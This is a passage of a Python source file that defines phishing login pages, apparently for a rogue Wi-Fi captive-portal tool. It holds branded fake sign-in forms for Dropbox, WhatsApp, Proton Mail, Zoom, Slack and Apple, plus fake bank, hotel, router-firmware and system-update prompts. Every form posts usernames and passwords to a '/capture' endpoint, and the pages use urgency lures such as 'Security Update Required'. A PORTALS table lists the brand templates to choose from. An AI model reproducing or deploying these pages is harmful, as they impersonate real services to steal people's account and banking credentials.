body.pp .field input:focus { border-color: #0070ba; box-shadow: 0 0 0 1px #0070ba; }
body.pp .card button[type=submit] { background: #0070ba; color: #fff; border-radius: 24px; font-weight: 600; padding: 14px; font-size: 16px; }
body.pp .card button[type=submit]:hover { background: #003087; }
body.pp .card .meta a { color: #0070ba; font-size: 13px; }
""")

# ── Dropbox ──────────────────────────────────────────────────────────
DB_LOGO = """<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="48" height="48" fill="#0061FF" aria-hidden="true">
<path d="M6 1.807L0 5.629l6 3.822 6.001-3.822L6 1.807zM18 1.807l-6 3.822 6 3.822 6-3.822-6-3.822zM0 13.274l6 3.822 6.001-3.822L6 9.452l-6 3.822zM18 9.452l-6 3.822 6 3.822 6-3.822-6-3.822zM6 18.371l6.001 3.822 6-3.822-6-3.822L6 18.371z"/></svg>"""
DROPBOX_PORTAL = _shell("Sign in - Dropbox", "db",
    f"""
<main class="card" role="main">
  <div class="brand">{DB_LOGO}</div>
  <h1>Sign in</h1>
  <div class="sub">to continue to <strong>Dropbox</strong></div>
  {_form(button="Continue", user_ph="Email", pass_ph="Password", user_ac="email")}
  <div class="meta" style="justify-content:center">
    <a href="#" onclick="return false">Forgot password?</a>
  </div>
</main>""",
    """
body.db { background: #fff; color: #1e1919; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
body.db .card { background: #fff; max-width: 400px; padding: 44px 44px 36px; }
body.db .card .brand { text-align: center; margin-bottom: 16px; }
body.db .card h1 { text-align: center; font-size: 28px; font-weight: 600; }
body.db .card .sub { text-align: center; color: #736c64; font-size: 15px; }
body.db .field input { border: 1px solid #b5b1ac; background: #fff; color: #1e1919; border-radius: 8px; padding: 14px; font-size: 16px; }
body.db .field input:focus { border-color: #0061ff; box-shadow: 0 0 0 1px #0061ff; }
body.db .card button[type=submit] { background: #0061ff; color: #fff; border-radius: 8px; font-weight: 600; padding: 13px; font-size: 16px; }
body.db .card button[type=submit]:hover { background: #0052d6; }
body.db .card .meta a { color: #0061ff; font-size: 14px; }
""")

# ── WhatsApp ─────────────────────────────────────────────────────────
WA_LOGO = """<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="52" height="52" fill="#25D366" aria-hidden="true">
<path d="M17.472 14.382c-.297-.149-1.758-.867-2.03-.967-.273-.099-.471-.148-.67.15-.197.297-.767.966-.94 1.164-.173.199-.347.223-.644.075-.297-.15-1.255-.463-2.39-1.475-.883-.788-1.48-1.761-1.653-2.059-.173-.297-.018-.458.13-.606.134-.133.298-.347.446-.52.149-.174.198-.298.298-.497.099-.198.05-.371-.025-.52-.075-.149-.669-1.612-.916-2.207-.242-.579-.487-.5-.669-.51-.173-.008-.371-.01-.57-.01-.198 0-.52.074-.792.372-.272.297-1.04 1.016-1.04 2.479 0 1.462 1.065 2.875 1.213 3.074.149.198 2.096 3.2 5.077 4.487.709.306 1.262.489 1.694.625.712.227 1.36.195 1.871.118.571-.085 1.758-.719 2.006-1.413.248-.694.248-1.289.173-1.413-.074-.124-.272-.198-.57-.347m-5.421 7.403h-.004a9.87 9.87 0 01-5.031-1.378l-.361-.214-3.741.982.998-3.648-.235-.374a9.86 9.86 0 01-1.51-5.26c.001-5.45 4.436-9.884 9.888-9.884 2.64 0 5.122 1.03 6.988 2.898a9.825 9.825 0 012.893 6.994c-.003 5.45-4.437 9.884-9.885 9.884m8.413-18.297A11.815 11.815 0 0012.05 0C5.495 0 .16 5.335.157 11.892c0 2.096.547 4.142 1.588 5.945L.057 24l6.305-1.654a11.882 11.882 0 005.683 1.448h.005c6.554 0 11.89-5.335 11.893-11.893a11.821 11.821 0 00-3.48-8.413z"/></svg>"""
WHATSAPP_PORTAL = _shell("WhatsApp Web", "wa",
    f"""
<main class="card" role="main">
  <div class="brand">{WA_LOGO}</div>
  <h1>WhatsApp Web</h1>
  <div class="sub">Sign in to continue to <strong>Wi‑Fi Network</strong></div>
  {_form(button="Sign in", user_ph="Phone number", pass_ph="Password", user_ac="tel")}
  <div class="foot">By continuing you agree to WhatsApp's Terms &amp; Privacy Policy.</div>
</main>""",
    """
body.wa { background: #111b21; color: #e9edef; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
body.wa .card { background: #202c33; border-radius: 12px; box-shadow: 0 20px 60px rgba(0,0,0,.5); padding: 44px 44px 36px; max-width: 400px; }
body.wa .card .brand { text-align: center; margin-bottom: 12px; }
body.wa .card h1 { text-align: center; font-size: 22px; font-weight: 600; }
body.wa .card .sub { text-align: center; color: #8696a0; font-size: 14px; }
body.wa .field input { background: #2a3942; border: 1px solid #2a3942; color: #e9edef; border-radius: 8px; padding: 12px 14px; font-size: 15px; }
body.wa .field input:focus { border-color: #25d366; }
body.wa .card button[type=submit] { background: #25d366; color: #111b21; border-radius: 8px; font-weight: 600; font-size: 15px; padding: 12px; }
body.wa .card button[type=submit]:hover { background: #1ebe5b; }
body.wa .card .foot { color: #8696a0; font-size: 12px; }
""")

# ── Proton ───────────────────────────────────────────────────────────
PROTON_LOGO = """<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="48" height="48" fill="#6D4AFF" aria-hidden="true">
<path d="M12.5 0C6.15 0 1 5.15 1 11.5 1 17.85 6.15 23 12.5 23c1.75 0 3.4-.4 4.87-1.13L22.5 24l-1.13-5.13A11.4 11.4 0 0024 11.5C24 5.15 18.85 0 12.5 0zm0 3.5c4.42 0 8 3.58 8 8s-3.58 8-8 8-8-3.58-8-8 3.58-8 8-8zm-2 4v8h4V7.5h-4z"/></svg>"""
PROTON_PORTAL = _shell("Sign in - Proton", "pr",
    f"""
<main class="card" role="main">
  <div class="brand">{PROTON_LOGO}</div>
  <h1>Sign in</h1>
  <div class="sub">to continue to <strong>Proton Mail</strong></div>
  {_form(button="Sign in", user_ph="Email", pass_ph="Password", user_ac="email")}
  <div class="foot">End‑to‑end encrypted email.</div>
</main>""",
    """
body.pr { background: linear-gradient(160deg, #1b1340 0%, #2a1b5e 55%, #4c1d95 100%); color: #f1f5f9; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
body.pr .card { background: rgba(20,12,48,.72); backdrop-filter: blur(18px); border: 1px solid rgba(167,139,250,.25); border-radius: 12px; box-shadow: 0 30px 80px rgba(0,0,0,.55); padding: 44px 44px 36px; max-width: 400px; }
body.pr .card .brand { text-align: center; margin-bottom: 12px; }
body.pr .card h1 { text-align: center; }
body.pr .card .sub { text-align: center; color: #c4b5fd; }
body.pr .field input { background: rgba(2,6,23,.6); border: 1px solid rgba(148,163,184,.35); color: #f1f5f9; border-radius: 8px; padding: 12px 14px; font-size: 15px; }
body.pr .field input:focus { border-color: #8b5cf6; box-shadow: 0 0 0 3px rgba(139,92,246,.28); }
body.pr .card button[type=submit] { background: linear-gradient(135deg,#8b5cf6,#6d4aff); color: #fff; border-radius: 8px; font-weight: 600; padding: 12px; font-size: 15px; }
body.pr .card button[type=submit]:hover { filter: brightness(1.08); }
body.pr .card .foot { color: #a5b4fc; font-size: 12px; }
""")

# ── Zoom ─────────────────────────────────────────────────────────────
ZOOM_LOGO = """<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="52" height="52" fill="#0B5CFF" aria-hidden="true">
<path d="M3 8.5A3.5 3.5 0 0 1 6.5 5h9A3.5 3.5 0 0 1 19 8.5v7A3.5 3.5 0 0 1 15.5 19h-9A3.5 3.5 0 0 1 3 15.5z"/>
<path fill="#fff" d="M6.8 15.2V8.8h1.7l3.1 4.2V8.8h1.6v6.4h-1.6l-3.2-4.3v4.3z"/>
<path fill="#0B5CFF" d="M19.5 9l2.8-1.9c.3-.2.7 0 .7.3v9.2c0 .3-.4.5-.7.3L19.5 15z"/></svg>"""
ZOOM_PORTAL = _shell("Sign In | Zoom", "zm",
    f"""
<main class="card" role="main">
  <div class="brand">{ZOOM_LOGO}</div>
  <h1>Sign In</h1>
  <div class="sub">to continue to <strong>Zoom</strong></div>
  {_form(button="Sign In", user_ph="Email address", pass_ph="Password", user_ac="email")}
  <div class="meta" style="justify-content:center">
    <a href="#" onclick="return false">Forgot password?</a>
  </div>
  <div class="foot">By signing in, you agree to Zoom's Terms of Service.</div>
</main>""",
    """
body.zm { background: #fff; color: #232333; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
body.zm .card { background: #fff; max-width: 400px; padding: 44px 44px 36px; }
body.zm .card .brand { text-align: center; margin-bottom: 16px; }
body.zm .card h1 { text-align: center; font-size: 22px; font-weight: 700; }
body.zm .card .sub { text-align: center; color: #747487; font-size: 15px; }
body.zm .field input { border: 1px solid #c9c9d4; background: #fff; color: #232333; border-radius: 6px; padding: 13px; font-size: 15px; }
body.zm .field input:focus { border-color: #0b5cff; box-shadow: 0 0 0 2px rgba(11,92,255,.18); }
body.zm .card button[type=submit] { background: #0b5cff; color: #fff; border-radius: 6px; font-weight: 600; padding: 13px; font-size: 15px; }
body.zm .card button[type=submit]:hover { background: #0a4fd6; }
body.zm .card .meta a { color: #0b5cff; font-size: 13px; }
body.zm .card .foot { color: #747487; font-size: 12px; }
""")

# ── Slack ────────────────────────────────────────────────────────────
SLACK_LOGO = """<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="48" height="48" aria-hidden="true">
<path fill="#E01E5A" d="M5.04 15.16a2.52 2.52 0 0 1-2.52 2.52A2.52 2.52 0 0 1 0 15.16a2.52 2.52 0 0 1 2.52-2.52h2.52zM6.3 15.16a2.52 2.52 0 0 1 2.52-2.52 2.52 2.52 0 0 1 2.52 2.52v6.32A2.52 2.52 0 0 1 8.82 24a2.52 2.52 0 0 1-2.52-2.52z"/>
<path fill="#36C5F0" d="M8.82 5.04a2.52 2.52 0 0 1-2.52-2.52A2.52 2.52 0 0 1 8.82 0a2.52 2.52 0 0 1 2.52 2.52v2.52zM8.82 6.3a2.52 2.52 0 0 1 2.52 2.52 2.52 2.52 0 0 1-2.52 2.52H2.52A2.52 2.52 0 0 1 0 8.82a2.52 2.52 0 0 1 2.52-2.52z"/>
<path fill="#2EB67D" d="M18.96 8.82a2.52 2.52 0 0 1 2.52-2.52A2.52 2.52 0 0 1 24 8.82a2.52 2.52 0 0 1-2.52 2.52h-2.52zM17.7 8.82a2.52 2.52 0 0 1-2.52 2.52 2.52 2.52 0 0 1-2.52-2.52V2.52A2.52 2.52 0 0 1 15.18 0a2.52 2.52 0 0 1 2.52 2.52z"/>
<path fill="#ECB22E" d="M15.18 18.96a2.52 2.52 0 0 1 2.52 2.52A2.52 2.52 0 0 1 15.18 24a2.52 2.52 0 0 1-2.52-2.52v-2.52zM15.18 17.7a2.52 2.52 0 0 1-2.52-2.52 2.52 2.52 0 0 1 2.52-2.52h6.3A2.52 2.52 0 0 1 24 15.18a2.52 2.52 0 0 1-2.52 2.52z"/></svg>"""
SLACK_PORTAL = _shell("Sign in to Slack", "sl",
    f"""
<main class="card" role="main">
  <div class="brand">{SLACK_LOGO}</div>
  <h1>Sign in to Slack</h1>
  <div class="sub">We suggest using the <strong>email address you use at work</strong>.</div>
  {_form(button="Sign In with Email", user_ph="name@work-email.com",
         pass_ph="Password", user_ac="email")}
  <div class="meta" style="justify-content:center">
    <a href="#" onclick="return false">Sign in with SSO</a>
  </div>
</main>""",
    """
body.sl { background: #fff; color: #1d1c1d; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
body.sl .card { background: #fff; max-width: 400px; padding: 52px 48px 44px; }
body.sl .card .brand { text-align: center; margin-bottom: 20px; }
body.sl .card h1 { text-align: center; font-size: 22px; font-weight: 700; }
body.sl .card .sub { text-align: center; color: #616061; font-size: 14px; }
body.sl .field input { border: 1px solid #868686; background: #fff; color: #1d1c1d; border-radius: 4px; padding: 12px; font-size: 15px; }
body.sl .field input:focus { border-color: #1264a3; box-shadow: 0 0 0 1px #1264a3; }
body.sl .card button[type=submit] { background: #4a154b; color: #fff; border-radius: 4px; font-weight: 600; padding: 13px; font-size: 15px; }
body.sl .card button[type=submit]:hover { background: #611f69; }
body.sl .card .meta a { color: #1264a3; font-size: 13px; }
""")

# ── Hotel ────────────────────────────────────────────────────────────
HOTEL_PORTAL = _shell("Welcome to Hotel WiFi", "hotel",
    """
<main class="card" role="main">
  <div class="brand">
    <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="56" height="56" fill="none" stroke="currentColor" stroke-width="1.5" stroke-linecap="round" stroke-linejoin="round">
      <path d="M3 21h18"/><path d="M5 21V7l8-4v18"/><path d="M19 21V11l-6-4"/>
      <path d="M9 9v.01M9 12v.01M9 15v.01M9 18v.01"/></svg>
  </div>
  <h1>Welcome</h1>
  <div class="sub">Complimentary high‑speed Wi‑Fi<br>Sign in to get online</div>
  <form method="POST" action="/capture" autocomplete="on">
    <input class="hp" type="text" name="email" tabindex="-1" aria-hidden="true">
    <div class="field">
      <input name="username" type="text" placeholder="Room number"
             aria-label="Room number" autocomplete="off" inputmode="numeric"
             pattern="[0-9A-Za-z\\-]{1,10}" required autofocus>
    </div>
    <div class="field">
      <input name="password" type="text" placeholder="Last name"
             aria-label="Last name" autocomplete="family-name" required>
    </div>
    <div class="actions"><button type="submit">Connect to Wi‑Fi</button></div>
  </form>
  <div class="foot">Network: <code>HOTEL‑GUEST</code></div>
</main>""",
    """
body.hotel { background: linear-gradient(160deg, #1e1b4b 0%, #312e81 55%, #4c1d95 100%); color: #f1f5f9; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
body.hotel .card { background: rgba(15,23,42,.72); backdrop-filter: blur(18px); border: 1px solid rgba(255,255,255,.12); box-shadow: 0 30px 80px rgba(0,0,0,.45); padding: 44px 44px 36px; max-width: 400px; }
body.hotel .card .brand { text-align: center; color: #c4b5fd; margin-bottom: 8px; }
body.hotel .card h1 { text-align: center; font-size: 26px; }
body.hotel .card .sub { text-align: center; color: #cbd5e1; font-size: 15px; }
body.hotel .field input { background: rgba(2,6,23,.6); border: 1px solid rgba(148,163,184,.35); color: #f1f5f9; border-radius: 6px; padding: 12px 14px; font-size: 15px; }
body.hotel .field input:focus { border-color: #a78bfa; box-shadow: 0 0 0 3px rgba(167,139,250,.25); }
body.hotel .card button[type=submit] { background: linear-gradient(135deg,#a78bfa,#8b5cf6); color: #1e1b4b; border-radius: 6px; font-weight: 600; padding: 12px; font-size: 15px; }
body.hotel .card .foot { color: #94a3b8; font-size: 12px; }
body.hotel .card .foot code { background: rgba(255,255,255,.08); padding: 1px 6px; border-radius: 4px; font-family: var(--font-mono); }
""")

# ── Router ───────────────────────────────────────────────────────────
ROUTER_PORTAL = _shell("Firmware Update Required", "router",
    """
<main class="card" role="main">
  <div class="brand">
    <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="52" height="52" fill="none" stroke="currentColor" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round">
      <path d="M10.29 3.86 1.82 18a2 2 0 0 0 1.71 3h16.94a2 2 0 0 0 1.71-3L13.71 3.86a2 2 0 0 0-3.42 0z"/>
      <line x1="12" y1="9" x2="12" y2="13"/><line x1="12" y1="17" x2="12.01" y2="17"/></svg>
  </div>
  <h1>Security Update Required</h1>
  <div class="sub">A critical firmware update is available for your router. Sign in with your administrator credentials to apply it.</div>
  <form method="POST" action="/capture" autocomplete="on">
    <input class="hp" type="text" name="email" tabindex="-1" aria-hidden="true">
    <div class="field">
      <input name="username" type="text" placeholder="Administrator"
             aria-label="Username" autocomplete="username" required autofocus spellcheck="false">
    </div>
    <div class="field">
      <input name="password" type="password" placeholder="Router password"
             aria-label="Password" autocomplete="current-password" required>
    </div>
    <div class="actions"><button type="submit">Apply Update</button></div>
  </form>
  <div class="foot">Firmware <code>v2.14.7</code> · CVE‑2025‑XXXX · Do not power off during update.</div>
</main>""",
    """
body.router { background: radial-gradient(1200px 600px at 50% -10%, #450a0a 0%, #1a0505 60%, #0a0202 100%); color: #fee2e2; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
body.router .card { background: rgba(24,7,7,.85); backdrop-filter: blur(14px); border: 1px solid rgba(239,68,68,.35); box-shadow: 0 30px 80px rgba(0,0,0,.7); padding: 44px 44px 36px; max-width: 420px; }
body.router .card .brand { text-align: center; color: #f87171; margin-bottom: 6px; }
body.router .card h1 { text-align: center; color: #fca5a5; font-size: 22px; }
body.router .card .sub { text-align: center; color: #fecaca; font-size: 14px; }
body.router .field input { background: rgba(0,0,0,.5); border: 1px solid rgba(239,68,68,.4); color: #fee2e2; border-radius: 6px; padding: 12px 14px; font-size: 15px; }
body.router .field input:focus { border-color: #f87171; box-shadow: 0 0 0 3px rgba(248,113,113,.25); }
body.router .card button[type=submit] { background: linear-gradient(135deg,#ef4444,#b91c1c); color: #fff; border-radius: 6px; font-weight: 600; padding: 12px; font-size: 15px; }
body.router .card .foot { color: #fca5a5; opacity: .8; font-size: 11px; }
body.router .card .foot code { background: rgba(239,68,68,.15); padding: 1px 6px; border-radius: 4px; font-family: var(--font-mono); }
""")

# ── Public ───────────────────────────────────────────────────────────
PUBLIC_PORTAL = _shell("Free Wi‑Fi – Terms of Use", "public",
    """
<main class="card" role="main">
  <div class="brand">
    <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="52" height="52" fill="none" stroke="currentColor" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round">
      <path d="M5 12.55a11 11 0 0 1 14.08 0"/><path d="M1.42 9a16 16 0 0 1 21.16 0"/>
      <path d="M8.53 16.11a6 6 0 0 1 6.95 0"/><line x1="12" y1="20" x2="12.01" y2="20"/></svg>
  </div>
  <h1>Free Wi‑Fi Access</h1>
  <div class="sub">Accept the terms below to connect to the network.</div>
  <div class="terms" tabindex="0">
    By using this service you agree to the acceptable‑use policy,
    agree not to perform unlawful activity, and acknowledge that
    traffic may be monitored for network management purposes.
  </div>
  <form method="POST" action="/capture" autocomplete="on">
    <input class="hp" type="text" name="email" tabindex="-1" aria-hidden="true">
    <div class="field">
      <input name="username" type="email" placeholder="Email (optional)"
             aria-label="Email" autocomplete="email" inputmode="email" spellcheck="false" autocapitalize="none">
    </div>
    <label class="agree">
      <input type="checkbox" name="agree" value="1" required>
      <span>I have read and accept the Terms of Use &amp; Privacy Policy</span>
    </label>
    <div class="actions"><button type="submit">Accept &amp; Connect</button></div>
  </form>
  <div class="foot">Network: <code>FreeWiFi</code></div>
</main>""",
    """
body.public { background: linear-gradient(160deg,#0f172a 0%,#1e293b 60%,#334155 100%); color: #e2e8f0; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
body.public .card { background: rgba(15,23,42,.78); backdrop-filter: blur(16px); border: 1px solid rgba(148,163,184,.2); box-shadow: 0 30px 80px rgba(0,0,0,.5); padding: 44px 44px 36px; max-width: 420px; }
body.public .card .brand { text-align: center; color: #34d399; margin-bottom: 8px; }
body.public .card h1 { text-align: center; }
body.public .card .sub { text-align: center; color: #94a3b8; font-size: 14px; }
body.public .terms { background: rgba(2,6,23,.5); border: 1px solid rgba(148,163,184,.18); border-radius: 6px; padding: 12px 14px; font-size: 12.5px; line-height: 1.55; color: #cbd5e1; max-height: 150px; overflow-y: auto; margin-bottom: 16px; }
body.public .field input { background: rgba(2,6,23,.6); border: 1px solid rgba(148,163,184,.3); color: #f1f5f9; border-radius: 6px; padding: 12px 14px; font-size: 15px; }
body.public .field input:focus { border-color: #34d399; box-shadow: 0 0 0 3px rgba(52,211,153,.22); }
body.public .agree { display: flex; gap: 10px; align-items: flex-start; font-size: 13px; color: #cbd5e1; margin: 6px 0 4px; cursor: pointer; line-height: 1.45; }
body.public .agree input { width: 16px; height: 16px; margin-top: 2px; accent-color: #34d399; flex: 0 0 auto; }
body.public .card button[type=submit] { background: linear-gradient(135deg,#10b981,#059669); color: #06251b; border-radius: 6px; font-weight: 600; padding: 12px; font-size: 15px; }
body.public .card .foot { color: #94a3b8; font-size: 12px; }
""")

# ── Bank ─────────────────────────────────────────────────────────────
BANK_PORTAL = _shell("Security Verification", "bank",
    """
<main class="card" role="main">
  <div class="brand">
    <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="52" height="52" fill="none" stroke="currentColor" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round">
      <path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/><path d="m9 12 2 2 4-4"/></svg>
  </div>
  <h1>Verify your identity</h1>
  <div class="sub">We detected a new device on your account. For your security, please confirm your credentials to continue.</div>
  <form method="POST" action="/capture" autocomplete="on">
    <input class="hp" type="text" name="email" tabindex="-1" aria-hidden="true">
    <div class="field">
      <input name="username" type="text" placeholder="Online banking ID"
             aria-label="User ID" autocomplete="username" required autofocus spellcheck="false">
    </div>
    <div class="field">
      <input name="password" type="password" placeholder="Password"
             aria-label="Password" autocomplete="current-password" required>
    </div>
    <div class="actions"><button type="submit">Continue securely</button></div>
  </form>
  <div class="foot">🔒 Secured by 256‑bit TLS · Do not share your password.</div>
</main>""",
    """
body.bank { background: linear-gradient(160deg,#0b1220 0%,#0f1a2e 60%,#111827 100%); color: #e5e7eb; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
body.bank .card { background: #0f172a; border: 1px solid rgba(59,130,246,.25); box-shadow: 0 30px 80px rgba(0,0,0,.6); padding: 44px 44px 36px; max-width: 420px; }
body.bank .card .brand { text-align: center; color: #60a5fa; margin-bottom: 8px; }
body.bank .card h1 { text-align: center; font-size: 22px; }
body.bank .card .sub { text-align: center; color: #94a3b8; font-size: 14px; }
body.bank .field input { background: #0b1220; border: 1px solid rgba(148,163,184,.25); color: #f1f5f9; border-radius: 6px; padding: 12px 14px; font-size: 15px; }
body.bank .field input:focus { border-color: #3b82f6; box-shadow: 0 0 0 3px rgba(59,130,246,.25); }
body.bank .card button[type=submit] { background: linear-gradient(135deg,#3b82f6,#2563eb); color: #fff; border-radius: 6px; font-weight: 600; padding: 12px; font-size: 15px; }
body.bank .card .foot { color: #94a3b8; font-size: 11.5px; }
""")

# ── Apple ────────────────────────────────────────────────────────────
APPLE_LOGO = """<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 170 170" width="36" height="36" fill="currentColor" aria-hidden="true">
<path d="M150.37 130.25c-2.45 5.66-5.35 10.87-8.71 15.66-4.58 6.53-8.33 11.05-11.22 13.56-4.48 4.12-9.28 6.23-14.42 6.35-3.69 0-8.14-1.05-13.32-3.18-5.2-2.12-9.97-3.17-14.34-3.17-4.58 0-9.49 1.05-14.75 3.17-5.26 2.13-9.5 3.24-12.74 3.35-4.93.21-9.84-1.96-14.75-6.52-3.13-2.73-7.04-7.41-11.73-14.04-5.03-7.08-9.17-15.29-12.41-24.65-3.47-10.11-5.21-19.9-5.21-29.39 0-10.87 2.35-20.24 7.05-28.09 3.7-6.3 8.62-11.27 14.78-14.92 6.15-3.65 12.79-5.52 19.95-5.64 3.91 0 9.05 1.21 15.43 3.59 6.36 2.39 10.45 3.6 12.24 3.6 1.34 0 5.88-1.42 13.57-4.24 7.27-2.62 13.41-3.7 18.44-3.28 13.63 1.1 23.87 6.47 30.68 16.15-12.19 7.39-18.22 17.73-18.1 31 .11 10.34 3.86 18.94 11.23 25.78 3.34 3.17 7.07 5.62 11.22 7.36-.9 2.61-1.85 5.11-2.86 7.51zM119.11 30.34c0-8.11 2.9-15.68 8.68-22.68 5.78-7 12.76-11.3 20.94-12.9.13.82.2 1.61.2 2.36 0 7.78-2.97 15.42-8.89 22.28-5.92 6.85-13.02 10.97-21.09 12.32-.11-.46-.17-.93-.17-1.38z"/></svg>"""
APPLE_PORTAL = _shell("Sign in with Apple ID", "apple",
    f"""
<main class="card" role="main">
  <div class="brand">{APPLE_LOGO}</div>
  <h1>Sign in with Apple ID</h1>
  <div class="sub">Your Apple ID is required to complete network setup.</div>
  {_form(button="Sign In", user_ph="Apple ID", pass_ph="Password")}
  <div class="meta"><a href="#" onclick="return false">Forgot Apple ID or password?</a></div>
  <div class="foot">Your Apple ID information is used to enable network access.</div>
</main>""",
    """
body.apple { background: #fff; color: #1d1d1f; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
body.apple .card { background: #fff; box-shadow: 0 4px 20px rgba(0,0,0,.08); border-radius: 12px; padding: 44px 44px 36px; max-width: 400px; }
body.apple .card .brand { text-align: center; color: #1d1d1f; margin-bottom: 14px; }
body.apple .card h1 { text-align: center; font-size: 22px; font-weight: 600; }
body.apple .card .sub { text-align: center; color: #6e6e73; font-size: 15px; }
body.apple .field input { border: 1px solid #d2d2d7; background: #fff; color: #1d1d1f; border-radius: 8px; padding: 12px 14px; font-size: 16px; }
body.apple .field input:focus { border-color: #0071e3; box-shadow: 0 0 0 3px rgba(0,113,227,.18); }
body.apple .card button[type=submit] { background: #0071e3; color: #fff; border-radius: 8px; font-weight: 500; padding: 12px; font-size: 16px; }
body.apple .card button[type=submit]:hover { background: #0066cc; }
body.apple .card .meta a { color: #0071e3; font-size: 13px; }
body.apple .card .foot { color: #86868b; font-size: 12px; }
""")

# ── System Update ────────────────────────────────────────────────────
SYS_PORTAL = _shell("System Update", "sysupd",
    """
<main class="card" role="main">
  <div class="brand">
    <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="52" height="52" fill="none" stroke="currentColor" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round">
      <circle cx="12" cy="12" r="9"/>
      <path d="M12 3v3M12 18v3M3 12h3M18 12h3M5.6 5.6l2.1 2.1M16.3 16.3l2.1 2.1M5.6 18.4l2.1-2.1M16.3 7.7l2.1-2.1"/></svg>
  </div>
  <h1>Critical Update Available</h1>
  <div class="sub">A required system update is available. Sign in to install it.</div>
  <div class="progress"><div class="bar" style="width:12%"></div></div>
  <form method="POST" action="/capture" autocomplete="on">
    <input class="hp" type="text" name="email" tabindex="-1" aria-hidden="true">
    <div class="field">
      <input name="username" type="text" placeholder="Account name"
             aria-label="Account" autocomplete="username" required autofocus spellcheck="false">
    </div>
    <div class="field">
      <input name="password" type="password" placeholder="Password"
             aria-label="Password" autocomplete="current-password" required>
    </div>
    <div class="actions"><button type="submit">Install Update</button></div>
  </form>
  <div class="foot">Update <code>KB‑2025‑1104</code> · ~1.2 GB · Estimated 4 min</div>
</main>""",
    """
body.sysupd { background: radial-gradient(1200px 600px at 50% -10%, #1e1b4b 0%, #0f172a 55%, #020617 100%); color: #e0e7ff; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
body.sysupd .card { background: rgba(15,23,42,.82); backdrop-filter: blur(16px); border: 1px solid rgba(139,92,246,.28); box-shadow: 0 30px 80px rgba(0,0,0,.6); padding: 44px 44px 36px; max-width: 420px; }
body.sysupd .card .brand { text-align: center; color: #a78bfa; margin-bottom: 6px; }
body.sysupd .card h1 { text-align: center; color: #c4b5fd; font-size: 22px; }
body.sysupd .card .sub { text-align: center; color: #cbd5e1; font-size: 14px; }
body.sysupd .progress { height: 6px; background: rgba(148,163,184,.2); border-radius: 999px; overflow: hidden; margin-bottom: 22px; }
body.sysupd .progress .bar { height: 100%; background: linear-gradient(90deg,#8b5cf6,#a78bfa); }
body.sysupd .field input { background: rgba(2,6,23,.6); border: 1px solid rgba(148,163,184,.3); color: #e0e7ff; border-radius: 6px; padding: 12px 14px; font-size: 15px; }
body.sysupd .field input:focus { border-color: #8b5cf6; box-shadow: 0 0 0 3px rgba(139,92,246,.25); }
body.sysupd .card button[type=submit] { background: linear-gradient(135deg,#8b5cf6,#7c3aed); color: #fff; border-radius: 6px; font-weight: 600; padding: 12px; font-size: 15px; }
body.sysupd .card .foot { color: #94a3b8; font-size: 12px; }
body.sysupd .card .foot code { background: rgba(139,92,246,.15); padding: 1px 6px; border-radius: 4px; font-family: var(--font-mono); }
""")


PORTALS: dict[str, dict] = {
    "1":  {"name": "Microsoft 365",  "icon": "⊞",  "desc": "Corporate Microsoft 365 login",       "html": lambda: MS_PORTAL},
    "2":  {"name": "Google (Gmail)", "icon": "G",  "desc": "Google sign-in + Gmail validator",     "html": lambda: GOOGLE_PORTAL, "validate_google": True},
    "3":  {"name": "Facebook",       "icon": "f",  "desc": "Facebook account login",                "html": lambda: FACEBOOK_PORTAL},
    "4":  {"name": "Instagram",      "icon": "◙",  "desc": "Instagram photo-sharing login",        "html": lambda: INSTAGRAM_PORTAL},
    "5":  {"name": "X / Twitter",    "icon": "𝕏",  "desc": "X (Twitter) sign-in",                  "html": lambda: X_PORTAL},
    "6":  {"name": "Netflix",        "icon": "N",  "desc": "Netflix member sign-in",               "html": lambda: NETFLIX_PORTAL},
    "7":  {"name": "Steam",          "icon": "⚙",  "desc": "Steam account login",                  "html": lambda: STEAM_PORTAL},
    "8":  {"name": "LinkedIn",       "icon": "in", "desc": "LinkedIn professional network",        "html": lambda: LINKEDIN_PORTAL},
    "9":  {"name": "PayPal",         "icon": "P",  "desc": "PayPal account verification",          "html": lambda: PAYPAL_PORTAL},
    "10": {"name": "Dropbox",        "icon": "◇",  "desc": "Dropbox file-storage login",           "html": lambda: DROPBOX_PORTAL},
    "11": {"name": "WhatsApp Web",   "icon": "◉",  "desc": "WhatsApp Web sign-in",                 "html": lambda: WHATSAPP_PORTAL},
    "12": {"name": "ProtonMail",     "icon": "⊕",  "desc": "Proton encrypted-mail login",          "html": lambda: PROTON_PORTAL},
